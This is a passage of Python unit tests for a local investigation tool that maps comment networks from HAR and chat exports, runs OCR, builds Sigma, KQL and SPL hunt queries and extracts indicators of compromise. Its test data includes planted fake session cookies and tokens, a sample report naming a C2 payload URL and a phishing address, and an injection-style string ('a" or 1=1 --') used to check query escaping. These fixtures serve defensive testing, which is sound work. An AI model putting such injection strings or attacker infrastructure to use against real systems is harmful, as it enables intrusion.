    return json.dumps({"log": {"version": "1.2", "creator": {"name": "test"}, "entries": entries}}).encode()


def _soc_entry(path, body, secrets, b64=False):
    """One recorded request, with every place a HAR keeps credentials filled with a planted secret."""
    import base64
    text = json.dumps(body)
    content = {"size": len(text), "mimeType": "application/json", "text": text}
    if b64:
        content.update(text=base64.b64encode(text.encode()).decode(), encoding="base64")
    cookie, token, auth = secrets
    return {"request": {"method": "GET", "url": "https://www.tiktok.com" + path + "?aweme_id=1&msToken=" + token + "&X-Bogus=" + token,
                        "headers": [{"name": "Cookie", "value": "sessionid=" + cookie}, {"name": "Authorization", "value": "Bearer " + auth}],
                        "cookies": [{"name": "sessionid", "value": cookie}], "queryString": [{"name": "msToken", "value": token}],
                        "postData": {"mimeType": "text/plain", "text": "msToken=" + token}},
            "response": {"status": 200, "headers": [{"name": "Set-Cookie", "value": "sid_tt=" + cookie}],
                         "cookies": [{"name": "sid_tt", "value": cookie}], "content": content}}


class TestSocialNetwork(unittest.TestCase):
    """The comment network: who replies to whom, from a TikTok HAR, a Discord or Reddit export, or a CSV / JSON list."""
    SECRETS = ("C00KIE" + "x9f2", "T0KEN" + "q7w1", "AUTH" + "h3k5")          # built at run time, never real

    @staticmethod
    def user(h, nick):
        return {"uid": "70" + str(len(h)), "unique_id": h, "nickname": nick, "sec_uid": "MS4wLjABAAAA" + h,
                "avatar_thumb": {"url_list": ["https://p16.example/a.jpeg?x-expires=1&x-signature=SIG" + h]}}

    def tiktok(self):
        U = self.user
        top = {"comments": [
            {"cid": "1", "text": "first! @bob_b look at this", "create_time": 1700000000, "user": U("alice", "Alice A"),
             "reply_id": "0", "reply_to_reply_id": "0",
             "reply_comment": [{"cid": "2", "text": "thanks", "create_time": 1700000100, "user": U("bob_b", "Bob"),
                                "reply_id": "1", "reply_to_reply_id": "0"}]},
            {"cid": "3", "text": "nice video", "create_time": 1700000200, "user": U("carol", "Carol"), "reply_id": "0",
             "reply_to_reply_id": "0"}], "cursor": 20, "has_more": 1}
        rep = {"comments": [
            {"cid": "2", "text": "thanks", "create_time": 1700000100, "user": U("bob_b", "Bob"), "reply_id": "1", "reply_to_reply_id": "0"},
            {"cid": "4", "text": "@Bob agreed", "create_time": 1700000300, "user": U("dave", "Dave"), "reply_id": "1",
             "reply_to_reply_id": "2", "reply_to_username": "bob_b"}]}
        other = {"request": {"url": "https://www.tiktok.com/api/item/detail/?msToken=" + self.SECRETS[1]},
                 "response": {"content": {"text": json.dumps({"comments": [{"cid": "99", "user": U("zed_other", "Z")}]})}}}
        return _soc_har([_soc_entry("/api/comment/list/", top, self.SECRETS),
                         _soc_entry("/api/comment/list/reply/", rep, self.SECRETS, b64=True), other])

    def test_tiktok_har_reads_only_the_comment_answers(self):
        r = dork.social_network(self.tiktok())
        self.assertNotIn("error", r)
        self.assertEqual((r["source"], r["items"], r["participants"]), ("TikTok comments (HAR)", 4, 4))
        self.assertEqual({(e["from"], e["to"], e["kind"]) for e in r["edges"]},
                         {("bob_b", "alice", "reply"), ("dave", "bob_b", "reply"), ("alice", "bob_b", "mention")})
        people = {p["name"]: p for p in r["people"]}
        self.assertEqual((people["alice"]["display"], people["bob_b"]["display"], people["dave"]["display"]), ("Alice A", "Bob", ""))
        self.assertEqual(people["bob_b"]["replies_got"], 1)                     # dave answered bob's reply, not alice's comment
        self.assertEqual(people["alice"]["mentions_got"], 0)
        self.assertNotIn("zed_other", people)                                    # an answer from another API is not a comment list
        self.assertIn("2 comment answers read from the HAR", r["notes"][0])
        self.assertEqual(r["time_range"], ["2023-11-14 22:13 UTC", "2023-11-14 22:18 UTC"])
        out = json.dumps(r)
        for word in self.SECRETS + ("sessionid", "sid_tt", "msToken", "Bearer", "Cookie", "X-Bogus", "MS4wLjABAAAA", "x-signature", "p16.example"):
            self.assertNotIn(word, out)

    def test_tiktok_har_without_comment_answers(self):
        r = dork.social_network(_soc_har([{"request": {"url": "https://www.tiktok.com/foryou"}, "response": {"content": {"text": "<html>"}}}]))
        self.assertIn("no TikTok comment answers", r["error"])
        self.assertIn("Network panel", r["error"])
        self.assertIn("error", dork.social_network(_soc_har([])))

    def test_discord_export(self):
        A = lambda n, nick=None, bot=False: {"id": "u" + n, "name": n, "discriminator": "0000", "nickname": nick or n, "isBot": bot}
        msgs = [
            {"id": "1", "type": "Default", "timestamp": "2024-03-01T10:00:00.123+00:00", "content": "hello all", "author": A("ann", "Annie"),
             "mentions": [], "reactions": [{"emoji": {"name": "x"}, "count": 2, "users": [A("ben"), A("cy")]}]},
            {"id": "2", "type": "Reply", "timestamp": "2024-03-01T10:01:00+00:00", "content": "hi ann", "author": A("ben"),
             "mentions": [A("ann")], "reference": {"messageId": "1", "channelId": "c", "guildId": "g"}},
            {"id": "3", "type": "Default", "timestamp": "2024-03-01T10:02:00Z", "content": "ping", "author": A("helper", bot=True),
             "mentions": [A("cy")]},
            {"id": "4", "type": "GuildMemberJoin", "timestamp": "2024-03-01T10:03:00Z", "content": "", "author": A("newbie")},
        ]
        r = dork.social_network(json.dumps({"guild": {"name": "Guild"}, "channel": {"name": "general"}, "messages": msgs}).encode())
        self.assertEqual((r["source"], r["items"], r["participants"], r["reactions"]), ("Discord (DiscordChatExporter JSON)", 3, 4, 2))
        self.assertEqual({(e["from"], e["to"], e["kind"]) for e in r["edges"]},
                         {("ben", "ann", "reaction"), ("cy", "ann", "reaction"), ("ben", "ann", "reply"), ("helper", "cy", "mention")})
        people = {p["name"]: p for p in r["people"]}
        self.assertTrue(people["helper"]["bot"])
        self.assertEqual(people["ann"]["display"], "Annie")
        self.assertNotIn("newbie", people)                                       # a join notice is not a message
        self.assertEqual(people["ann"]["mentions_got"], 0)                       # the reply ping is the reply itself
        self.assertIn("Discord channel #general on Guild.", r["notes"])

    def test_reddit_thread(self):
        def t1(i, a, body, parent, t, replies=""):
            return {"kind": "t1", "data": {"name": "t1_" + i, "author": a, "body": body, "parent_id": parent, "created_utc": t, "replies": replies}}
        L = lambda ch: {"kind": "Listing", "data": {"children": ch}}
        post = L([{"kind": "t3", "data": {"name": "t3_p", "author": "op", "title": "My post", "created_utc": 1700000000.0}}])
        comments = L([t1("a", "x1", "top level", "t3_p", 1700000100, L([
            t1("b", "op", "answer", "t1_a", 1700000200, L([t1("c", "[deleted]", "gone", "t1_b", 1700000300),
                                                            {"kind": "more", "data": {"count": 7, "children": ["q"]}}]))])),
            t1("d", "x2", "another", "t3_p", 1700000400)])
        r = dork.social_network(json.dumps([post, comments]).encode())
        self.assertEqual((r["source"], r["items"], r["participants"]), ("Reddit thread (.json)", 4, 3))
        self.assertEqual({(e["from"], e["to"]) for e in r["edges"]}, {("x1", "op"), ("op", "x1"), ("x2", "op")})
        self.assertIn("About 7 more comments", r["notes"][0])
        self.assertTrue(r["pairs"][0]["mutual"])

    def test_csv_with_semicolons_parent_ids_and_offsets(self):
        csvt = ("ID;User;Parent ID;Comment;Created At\n1;@Ann;;hello there;2024-01-01 10:00\n2;bob;1;yo @ann;2024-01-01 10:05\n"
                "3;cy;2;\"quoted; text\";2024-01-01T10:06:00+0100\n4;;1;no author;2024-01-01 10:07\n")
        r = dork.social_network(csvt.encode("utf-8-sig"))
        self.assertEqual((r["source"], r["items"]), ("CSV", 3))
        self.assertEqual({(e["from"], e["to"], e["kind"]) for e in r["edges"]}, {("bob", "Ann", "reply"), ("cy", "bob", "reply")})
        self.assertEqual(r["time_range"], ["2024-01-01 09:06 UTC", "2024-01-01 10:05 UTC"])
        self.assertIn("parent = “Parent ID”", r["notes"][0])
        self.assertEqual(r["hours"][9] + r["hours"][10], 3)

    def test_json_list_json_lines_and_errors(self):
        r = dork.social_network(json.dumps([{"user": {"screen_name": "a1"}, "in_reply_to_screen_name": "b1", "full_text": "hey",
                                             "created_at": 1700000000000}, {"user": "b1", "text": "hi"}]).encode())
        self.assertEqual((r["source"], [(e["from"], e["to"]) for e in r["edges"]]), ("JSON list", [("a1", "b1")]))
        self.assertEqual(r["time_range"][0], "2023-11-14 22:13 UTC")            # milliseconds
        r = dork.social_network(b'{"author":"a","reply_to":"b","text":"x"}\n\n{"author":"b","reply_to":"a","text":"y"}\n')
        self.assertTrue(r["pairs"][0]["mutual"])
        self.assertIn("no usable times", r["notes"][-1])
        self.assertIsNone(r["timeline"])
        for data, msg in ((b"", "Empty file"), (b"{", "not valid JSON"), (b"[1,2", "not valid JSON"), (b"[1,2,3]", "Unknown JSON"),
                          (b'{"a":1}', "Unknown JSON"), (b"a,b\n1,2\n", "author column"), (b'[{"x":1}]', "author field"),
                          (b"author,text\n", "No rows found"), (b"author,text\n,hello\n", "No comments")):
            self.assertIn(msg, dork.social_network(data).get("error", ""), data)

    def test_signals(self):
        rows = [["author", "reply_to", "text", "time"]]
        T = 1700000000
        for i, a in enumerate(["s1", "s2", "s3", "s4"]):          # the same longer text, with different links and handles
            rows.append([a, "", f"Vote for the new plan today, everyone!! https://x.example/{i} @someone{i}", T + i * 50])
        for a in ["t1", "t2", "t3", "t4"]:                         # a short stock phrase is not a signal
            rows.append([a, "", "thank you so much!!", T + 99])
        for i in range(2):                                         # two friends who answered before…
            rows.append([f"old{i}", "target", "earlier", T + 1000 + i])
        for i in range(6):                                         # …and six newcomers within five minutes
            rows.append([f"b{i}", "target", "you are wrong", T + 5000 + i * 50])
        rows.append(["old0", "target", "me again", T + 5100])
        for i in range(5): rows.append(["f1", "victim", f"reply {i}", T + 9000 + i])
        rows.append(["f1", "other", "x", T + 9100])
        buf = io.StringIO(); csv.writer(buf).writerows(rows)
        r = dork.social_network(buf.getvalue().encode())
        sig = r["signals"]
        self.assertEqual([(s["accounts"], s["posts"], s["names"]) for s in sig["same_text"]], [(4, 4, ["s1", "s2", "s3", "s4"])])
        self.assertEqual([(b["target"], b["accounts"], b["names"]) for b in sig["bursts"]],
                         [("target", 6, ["b0", "b1", "b2", "b3", "b4", "b5"])])
        self.assertEqual(sig["focus"], [{"account": "f1", "target": "victim", "replies": 5, "of": 6}])
        # spread the newcomers over an hour: no pile-on
        rows2 = [r_ if r_[0][:1] != "b" else [r_[0], r_[1], r_[2], T + 5000 + int(r_[0][1:]) * 700] for r_ in rows]
        buf = io.StringIO(); csv.writer(buf).writerows(rows2)
        self.assertEqual(dork.social_network(buf.getvalue().encode())["signals"]["bursts"], [])

    def test_clusters_pairs_network_and_determinism(self):
        rows = [["author", "reply_to", "time"]]
        for g, names in enumerate([["g1a", "g1b", "g1c", "g1d"], ["g2a", "g2b", "g2c"]]):
            for x in names:
                for y in names:
                    if x != y: rows.append([x, y, 1700000000 + g])
        rows.append(["g1a", "g2a", 1700000005])
        buf = io.StringIO(); csv.writer(buf).writerows(rows)
        data = buf.getvalue().encode()
        r = dork.social_network(data)
        self.assertEqual([(g["size"], sorted(g["members"])) for g in r["groups"]],
                         [(4, ["g1a", "g1b", "g1c", "g1d"]), (3, ["g2a", "g2b", "g2c"])])
        self.assertEqual(r["groups"][0]["interactions"], 12)
        people = {p["name"]: p for p in r["people"]}
        self.assertEqual((people["g1b"]["group"], people["g2c"]["group"]), (0, 1))
        ids = {n["id"] for n in r["network"]["nodes"]}
        self.assertEqual(len(ids), 7)
        self.assertTrue(all(a in ids and b in ids and w > 0 for a, b, w in r["network"]["links"]))
        self.assertTrue(all(p["mutual"] for p in r["pairs"] if p["a"][:2] == p["b"][:2]))
        self.assertEqual(r["interactions"], 12 + 6 + 1)
        self.assertEqual(json.dumps(r), json.dumps(dork.social_network(data)))      # same file, same answer

    def test_timeline_units(self):
        t = lambda rows: dork.social_network(("author,reply_to,time\n" + rows).encode())["timeline"]
        d = t("a,b,2024-01-01\nb,a,2024-01-05T10:00:00Z\n")
        self.assertEqual((d["unit"], d["points"]), ("day", [["2024-01-01", 1], ["2024-01-02", 0], ["2024-01-03", 0], ["2024-01-04", 0], ["2024-01-05", 1]]))
        m = t("a,b,2020-11-01\nb,a,2024-02-05T10:00:00Z\n")
        self.assertEqual((m["unit"], len(m["points"]), m["points"][0], m["points"][2], m["points"][-1]), ("month", 40, ["2020-11", 1], ["2021-01", 0], ["2024-02", 1]))
        y = t("a,b,1975-11-01\nb,a,2999-02-05\n")
        self.assertEqual((y["unit"], len(y["points"]), y["points"][-1]), ("year", 1025, ["2999", 1]))

    def test_when(self):
        w = dork._soc_when
        self.assertEqual(w(1700000000), 1700000000)
        self.assertEqual(w("1700000000123"), 1700000000.123)
        self.assertEqual(w("2023-11-14T22:13:20Z"), 1700000000)
        self.assertEqual(w("2023-11-14 23:13:20+0100"), 1700000000)
        self.assertEqual(w("2023-11-14T22:13:20.123456789+00:00"), 1700000000.123456)
        self.assertEqual(w("2023-11-14"), 1699920000)
        for bad in (None, True, "", "nan", "inf", "-1", 0, 10 ** 30, float("nan"), "2024-13-45", "yesterday", "12:30", [], {}):
            self.assertIsNone(w(bad), bad)

    def test_hostile_input_never_crashes(self):
        cases = [b"\xff\xfe\x00garbage", b"[" * 100000, b"{" * 100000 + b"}", b"\x00" * 1000, "ű;é\n\"x;y\n".encode(),
                 json.dumps({"log": {"entries": [None, 5, {"request": {"url": "http://[::1"}}, {"request": {"url": "/api/comment/list/"},
                                                  "response": {"content": {"text": "!!", "encoding": "base64"}}}]}}).encode(),
                 json.dumps({"log": {"entries": [{"request": {"url": "/api/comment/list/"}, "response": {"content": {"text": json.dumps(
                     {"comments": [None, 5, {"cid": 7, "user": None}, {"cid": "8", "user": {"unique_id": ["x"]}, "reply_comment": "no"}]})}}}]}}).encode(),
                 json.dumps({"messages": [None, {"author": "x"}, {"author": {"name": {"a": 1}}, "reactions": [{"users": [5, {"name": None}]}]}]}).encode(),
                 json.dumps([{"kind": "Listing", "data": {"children": [{"kind": "t1", "data": {"author": "a", "replies": {"kind": "Listing", "data": None}}},
                                                                      {"kind": "more", "data": {"count": "lots"}}]}}]).encode(),
                 json.dumps([{"author": "a", "time": 1e309, "reply_to": {"name": "b"}}, {"author": "b", "time": -5, "parent_id": [1]}]).encode(),
                 ("author,text\n" + "x," + "y" * 200000 + "\n").encode(), b"author\n" + b"a\n" * 50]
        for c in cases:
            r = dork.social_network(c)
            json.dumps(r)
            self.assertTrue("error" in r or r["items"] >= 1, c[:40])

    def test_large_file_is_quick(self):
        import random as _r
        rnd = _r.Random(5)
        buf = io.StringIO(); wr = csv.writer(buf); wr.writerow(["author", "reply_to", "text", "time"])
        for i in range(40000):
            wr.writerow([f"u{rnd.randrange(3000)}", f"u{rnd.randrange(3000)}" if rnd.random() < .7 else "", f"text {rnd.randrange(900)} @u{rnd.randrange(3000)}",
                         1700000000 + rnd.randrange(10 ** 7)])
        s0 = time.time()
        r = dork.social_network(buf.getvalue().encode())
        self.assertLess(time.time() - s0, 30)
        self.assertEqual(r["items"], 40000)
        self.assertLessEqual(len(r["network"]["nodes"]), 40)
        self.assertLessEqual(len(r["edges"]), 5000)

    def test_route_and_cli(self):
        st, ct, body, _ = dork.web_route_post("/api/social", self.tiktok())
        self.assertEqual(st, 200)
        self.assertEqual(json.loads(body)["items"], 4)
        self.assertNotIn(self.SECRETS[0].encode(), body)
        st, ct, body, _ = dork.web_route_post("/api/social", b"")
        self.assertEqual(st, 400)
        self.assertEqual(dork.web_route("/api/social")[0], 404)                    # upload only
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "comments.har")
            with open(p, "wb") as fh: fh.write(self.tiktok())
            r = run(["--social", p])
            out = r.stdout.decode("utf-8")
            self.assertEqual(r.returncode, 0, r.stderr)
            for want in ("COMMENT NETWORK", "TikTok comments (HAR)", "Most active accounts", "bob_b", "Strongest pairs"):
                self.assertIn(want, out)
            for s in self.SECRETS: self.assertNotIn(s, out)
        r = run(["--social", "-"], stdin="author,reply_to\na,b\nb,a\n")
        self.assertEqual(r.returncode, 0)
        self.assertIn("both ways", r.stdout.decode("utf-8"))
        self.assertEqual(run(["--social"]).returncode, 1)
        self.assertEqual(run(["--social", "-"], stdin="").returncode, 1)
        self.assertIn("--social", run(["--help"]).stdout.decode("utf-8"))

    def test_page(self):
        page = dork.WEB_PAGE
        nav = re.search(r'data-tab="idt".*?\n(.*?)\n', page).group(1)
        self.assertIn('data-tab="soc"', nav)                                      # right after ID → timestamp, in Investigation
        self.assertIn('<symbol id="i-chat"', page)
        sec = re.search(r'<section id="tab-soc" hidden>(.*?)</section>', page, re.S).group(1)
        for want in ('id="soc-file"', ".har", 'id="soc-msg"', 'id="soc-out"', "HAR files hold your login cookies",
                     "headers, cookies and the tokens in the links are skipped and never shown", "DiscordChatExporter",
                     "parsed on your own local server", "Nothing is fetched and nobody is looked up"):
            self.assertIn(want, sec)
        js = page_js("loadSoc", "renderSoc", "socNet", "socBars", "socLayout", "socToGraph", "socRows", "socTable", "socTip", "socTipAt")
        self.assertIn('fetch("/api/social", {method: "POST"', js)
        self.assertIn("32 * 1024 * 1024", js)
        self.assertNotIn("innerHTML", js)
        self.assertIn('$("soc-file").addEventListener("change", loadSoc);', page)
        self.assertIn("not proof", js)

    @unittest.skipUnless(shutil.which("node"), "node is not installed")
    def test_layout_js(self):
        """The drawing's layout, run in node: the same answer every time, every account inside the frame."""
        js = page_js("socLayout")
        prog = js + """
const out = {};
for (const [n, W, H] of [[1, 300, 300], [2, 720, 446], [27, 1080, 560], [40, 330, 314]]) {
  const nodes = Array.from({length: n}, (_, i) => ({id: "n" + i}));
  const links = [];
  for (let i = 1; i < n; i++) links.push(["n" + i, "n" + Math.floor(i / 3), 1 + (i % 4)]);
  const a = socLayout(nodes, links, W, H), b = socLayout(nodes, links, W, H);
  out[n] = {same: JSON.stringify(a) === JSON.stringify(b), inside: a.every(([x, y]) => x >= 0 && x <= W && y >= 0 && y <= H && isFinite(x) && isFinite(y)), count: a.length};
}
console.log(JSON.stringify(out));
"""
        with tempfile.TemporaryDirectory() as d:
            f = os.path.join(d, "layout.js")
            with open(f, "w", encoding="utf-8") as fh: fh.write(prog)
            r = subprocess.run(["node", f], stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr.decode("utf-8", "replace"))
        o = json.loads(r.stdout.decode("utf-8"))
        for n in ("1", "2", "27", "40"):
            self.assertEqual(o[n], {"same": True, "inside": True, "count": int(n)}, n)


class TestOCR(unittest.TestCase):
    """OCR runs Tesseract through pytesseract and Pillow, which are optional and not installed in CI: these tests put
    stand-ins in their place that behave like the real packages (the word table of image_to_data, get_languages)."""
    KEYS = ["level", "page_num", "block_num", "par_num", "line_num", "word_num", "left", "top", "width", "height",
            "conf", "text"]

    def words(self, rows):
        # rows: (block, paragraph, line, word, confidence); level 1 is the page, 5 a word, as in Tesseract's TSV
        d = {k: [] for k in self.KEYS}
        for vals in [(1, 1, 0, 0, 0, 0, 0, 0, 100, 100, -1, "")] + [(5, 1, b, p, ln, 1, 0, 0, 9, 9, c, w) for b, p, ln, w, c in rows]:
            for k, v in zip(self.KEYS, vals): d[k].append(v)
        return d

    def fakes(self, langs=("eng", "hun", "osd"), rows=(), no_tesseract=False):
        import types
        tess, pil, image = types.ModuleType("pytesseract"), types.ModuleType("PIL"), types.ModuleType("PIL.Image")

        class TesseractNotFoundError(EnvironmentError):
            pass

        class Img:
            mode = "P"
            def load(self): pass
            def convert(self, mode): i = Img(); i.mode = mode; return i
        calls = []

        def get_languages(config=""):
            if no_tesseract: raise TesseractNotFoundError()
            return list(langs)

        def image_to_data(img, lang=None, output_type=None):
            if no_tesseract: raise TesseractNotFoundError()
            calls.append((img.mode, lang, output_type))
            return self.words(rows)

        def open_(fh):
            if fh.read(4) != b"IMG!": raise OSError("cannot identify image file")
            return Img()
        tess.TesseractNotFoundError, tess.Output = TesseractNotFoundError, types.SimpleNamespace(DICT="dict")
        tess.get_languages, tess.image_to_data, tess.calls = get_languages, image_to_data, calls
        image.open, pil.Image = open_, image
        return mock.patch.dict(sys.modules, {"pytesseract": tess, "PIL": pil, "PIL.Image": image}), calls

    ROWS = [(1, 1, 1, "Budapest,", 96.5), (1, 1, 1, "Andrássy", "91"), (1, 1, 1, "út", 90), (1, 1, 2, "60", 88.0),
            (2, 1, 1, "Nyitva", 70), (2, 1, 1, "  ", -1)]

    def test_text_lines_paragraphs_and_confidence(self):
        patch, calls = self.fakes(rows=self.ROWS)
        with patch:
            r = dork.ocr_image(b"IMG!...")
        self.assertEqual(r["text"], "Budapest, Andrássy út\n60\n\nNyitva")
        self.assertEqual(r["confidence"], round((96.5 + 91 + 90 + 88 + 70) / 5 / 100, 2))   # word confidences only
        self.assertEqual((r["lang"], r["words"], r["chars"], r["notes"]), ("hun+eng", 5, len(r["text"]), []))
        self.assertEqual(calls, [("RGB", "hun+eng", "dict")])                                # a palette image is converted

    def test_missing_language_falls_back(self):
        patch, calls = self.fakes(langs=("eng", "osd"), rows=self.ROWS)
        with patch:
            r = dork.ocr_image(b"IMG!", "hun+eng")
            self.assertEqual(r["lang"], "eng")
            self.assertIn("tesseract-ocr-hun", r["notes"][0])
            r = dork.ocr_image(b"IMG!", "hun")                              # nothing asked for is there: English
            self.assertEqual(r["lang"], "eng")
            self.assertEqual(r["notes"][-1], "Read with English instead.")
        patch, calls = self.fakes(langs=("osd",), rows=self.ROWS)
        with patch:
            self.assertIn("tesseract-ocr-hun", dork.ocr_image(b"IMG!", "hun")["error"])

    def test_errors_name_what_to_install(self):
        patch, calls = self.fakes(no_tesseract=True)
        with patch:
            e = dork.ocr_image(b"IMG!")["error"]
            self.assertIn("tesseract-ocr", e)
            self.assertIn("pip install pytesseract pillow", e)
            self.assertNotIn("hunspell", e)
            self.assertIn("Not an image", dork.ocr_image(b"plain text")["error"])
        with mock.patch.dict(sys.modules, {"pytesseract": None}):         # the package is not installed
            self.assertIn("pip install pytesseract pillow", dork.ocr_image(b"IMG!")["error"])

    def test_no_text(self):
        patch, calls = self.fakes(rows=[(1, 1, 1, " ", -1)])
        with patch:
            r = dork.ocr_image(b"IMG!")
        self.assertEqual((r["text"], r["words"], r["confidence"]), ("", 0, 0.0))
        self.assertEqual(r["notes"], ["No text found in the image."])

    def test_cli_puts_the_text_alone_on_stdout(self):
        patch, calls = self.fakes(rows=self.ROWS)
        with tempfile.TemporaryDirectory() as td, patch:
            fp = os.path.join(td, "sign.png")
            with open(fp, "wb") as fh: fh.write(b"IMG!")
            rcs, outs, errs = [], [], []
            for argv in (["--ocr", fp], ["--ocr", fp, "--lang", "eng"], ["--ocr"], ["--ocr", os.path.join(td, "none.png")]):
                out, er = io.StringIO(), io.StringIO()
                with mock.patch.object(sys, "argv", ["dork.py"] + argv), redirect_stdout(out), redirect_stderr(er):
                    rcs.append(dork.cli_main())
                dork.CLI_MODE = False
                outs.append(out.getvalue()); errs.append(er.getvalue())
        self.assertEqual(rcs, [0, 0, 1, 1])
        self.assertEqual(outs[0], "Budapest, Andrássy út\n60\n\nNyitva\n")
        self.assertIn("languages hun+eng · 5 words", errs[0])
        self.assertEqual(calls[1][1], "eng")


class TestHuntQueries(unittest.TestCase):
    def test_kind_detection(self):
        cases = {"5d41402abc4b2a76b9719d911017c592": "md5",
                 "aaf4c61ddcc5e8a2dabede0f3b482cd9aea9434d": "sha1",
                 "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855": "sha256",
                 "185.220.101.4": "ip", "2001:db8::1": "ip",
                 "evil.example.com": "domain", "http://bad.io/x": "url",
                 "a@b.com": "email", "invoice.exe": "filename",
                 "CVE-2023-4863": "cve", "lateral movement": "generic"}
        for v, k in cases.items():
            self.assertEqual(dork._hunt_kind(v), k, v)

    def test_three_platforms(self):
        d = dork.hunt_queries("185.220.101.4")
        self.assertEqual(d["kind"], "ip")
        self.assertEqual({q["platform"] for q in d["queries"]}, {"Sigma", "KQL", "SPL"})
        kql = [q for q in d["queries"] if q["platform"] == "KQL"][0]["query"]
        self.assertIn("DeviceNetworkEvents", kql)
        self.assertIn("185.220.101.4", kql)

    def test_hash_field(self):
        d = dork.hunt_queries("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855")
        self.assertEqual(d["kind"], "sha256")
        self.assertTrue(any("SHA256 ==" in q["query"] for q in d["queries"]))

    def test_override_kind(self):
        d = dork.hunt_queries("abc", kind="domain")
        self.assertEqual(d["kind"], "domain")

    def test_escaping(self):
        d = dork.hunt_queries('a" or 1=1 --', kind="generic")
        # KQL/SPL use double-quoted strings: the embedded quote must be escaped
        for plat in ("KQL", "SPL"):
            q = [x for x in d["queries"] if x["platform"] == plat][0]["query"]
            self.assertIn('a\\" or 1=1', q)
        # Sigma uses a single-quoted YAML scalar: the single quote is doubled, no stray value in title
        sigma = [x for x in d["queries"] if x["platform"] == "Sigma"][0]["query"]
        self.assertIn("title: Keyword match\n", sigma)
        self.assertEqual(dork.hunt_queries("it's", kind="generic")["queries"][0]["query"].count("it''s"), 1)

    def test_control_chars_stripped(self):
        d = dork.hunt_queries("a\nb\tc", kind="generic")
        self.assertNotIn("\n", d["value"][1:])      # newline inside the value removed

    def test_empty(self):
        self.assertIn("error", dork.hunt_queries("  "))

    def test_route(self):
        import json as _json, urllib.parse
        st, ct, body, _ = dork.web_route("/api/hunt?q=" + urllib.parse.quote("evil.example.com"))
        self.assertEqual(st, 200)
        data = _json.loads(body)
        self.assertEqual(data["kind"], "domain")
        self.assertEqual(len(data["queries"]), 3)


class TestIocAndIp(unittest.TestCase):
    REPORT = ("C2 at hxxps://evil-cdn[.]com/payload.exe and 185.220.101[.]4, backup 2001:db8::1.\n"
              "Phish from attacker[@]mail-bad.ru, see http://192.168.1.10:8080/admin. Files dork.py, report.pdf.\n"
              "MD5 5d41402abc4b2a76b9719d911017c592 sha1 aaf4c61ddcc5e8a2dabede0f3b482cd9aea9434d\n"
              "sha256 2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824. cve-2023-4863.\n"
              "Noise: time 12:30, version 1.2.3.4.5, mac 00:1a:2b:3c:4d:5e, ip 999.1.1.1, sub.example.co.uk.")

    def test_extract(self):
        r = dork.extract_iocs(self.REPORT)
        self.assertEqual(r["url"], ["https://evil-cdn.com/payload.exe", "http://192.168.1.10:8080/admin"])
        self.assertEqual(r["domain"], ["evil-cdn.com", "sub.example.co.uk"])
        self.assertEqual(r["ipv4"], ["185.220.101.4", "192.168.1.10"])
        self.assertEqual(r["ipv6"], ["2001:db8::1"])
        self.assertEqual(r["email"], ["attacker@mail-bad.ru"])
        self.assertEqual(r["md5"], ["5d41402abc4b2a76b9719d911017c592"])
        self.assertEqual(r["sha1"], ["aaf4c61ddcc5e8a2dabede0f3b482cd9aea9434d"])
        self.assertEqual(len(r["sha256"]), 1)
        self.assertEqual(r["cve"], ["CVE-2023-4863"])
        self.assertEqual(list(r), [k for k, _ in dork.IOC_TYPES])

    def test_extract_empty_and_dedup(self):
        self.assertFalse(any(dork.extract_iocs("").values()))
        self.assertFalse(any(dork.extract_iocs("semmi érdekes itt, dork.py és report.pdf").values()))
        r = dork.extract_iocs("8.8.8.8 8.8.8.8 8[.]8[.]8[.]8")
        self.assertEqual(r["ipv4"], ["8.8.8.8"])

    def test_defang_refang(self):
        src = "https://evil.com/x?a=1 mail a@b.co 8.8.8.8 report.pdf"
        d = dork.defang(src)
        self.assertEqual(d, "hxxps://evil[.]com/x?a=1 mail a[@]b[.]co 8[.]8[.]8[.]8 report.pdf")
        self.assertEqual(dork.refang(d), src)
        self.assertEqual(dork.defang(d), d)                     # idempotent
        self.assertEqual(dork.refang("hxxp://a(.)b[dot]c[:]80"), "http://a.b.c:80")
        self.assertEqual(dork.refang("x(at)y[.]z"), "x@y.z")

    def test_ip_info(self):
        f = lambda x: dict(dork.ip_info(x)["facts"])
        self.assertEqual(f("8.8.8.8")["Type"], "public")
        self.assertEqual(len(dork.ip_info("8.8.8.8")["links"]), 8)
        self.assertEqual(f("10.1.2.3")["Type"], "private (not public)")
        self.assertEqual(dork.ip_info("10.1.2.3")["links"], [])
        self.assertEqual(f("127.0.0.1")["Type"], "loopback")
        self.assertEqual(f("fe80::1")["Type"], "link-local")
        self.assertEqual(f("224.0.0.1")["Type"], "multicast")
        n = f("192.168.0.0/22")
        self.assertEqual((n["Assignable hosts"], n["Broadcast"], n["Netmask"]), ("1 022", "192.168.3.255", "255.255.252.0"))
        self.assertEqual(n["Range"], "192.168.0.1 – 192.168.3.254")
        self.assertEqual(f("10.0.0.0/31")["Assignable hosts"], "2")
        self.assertEqual(f("192.168.1.77/24")["Network"], "192.168.1.0/24")   # host bits allowed
        self.assertEqual(dork.ip_info("1.2.3.4/32")["kind"], "address")
        self.assertEqual(dork.ip_info("8.8.8.0/24")["links"][0][0], "Shodan: net")
        self.assertIn("Address count", f("2001:db8::/48"))
        for bad in ("", "x", "300.1.1.1", "1.2.3", "10.0.0.0/33"):
            self.assertIsNone(dork.ip_info(bad), bad)

    def test_unix_time(self):
        self.assertEqual(dork.unix_time("1700000000"), "2023-11-14 22:13:20 UTC (s)")
        self.assertEqual(dork.unix_time("1700000000123"), "2023-11-14 22:13:20 UTC (ms)")
        self.assertEqual(dork.unix_time("1700000000123456"), "2023-11-14 22:13:20 UTC (µs)")
        for bad in ("123", "99999999999999999", "abc", "", "1700000000x"):
            self.assertIsNone(dork.unix_time(bad), bad)
        self.assertIn(("Unix timestamp", "2023-11-14 22:13:20 UTC (s)"), dork.decode_all("1700000000"))

    def test_web(self):
        get = lambda p, st=200: (lambda r: (self.assertEqual(r[0], st, r[2][:200]), json.loads(r[2]))[1])(dork.web_route(p))
        d = get("/api/iocs?text=" + urllib.parse.quote(self.REPORT))
        self.assertEqual(d["total"], 12)   # 2 url + 2 domain + 2 ipv4 + 1 ipv6 + 1 email + 3 hash + 1 cve
        self.assertIn("hxxps://evil-cdn[.]com", d["defanged"])
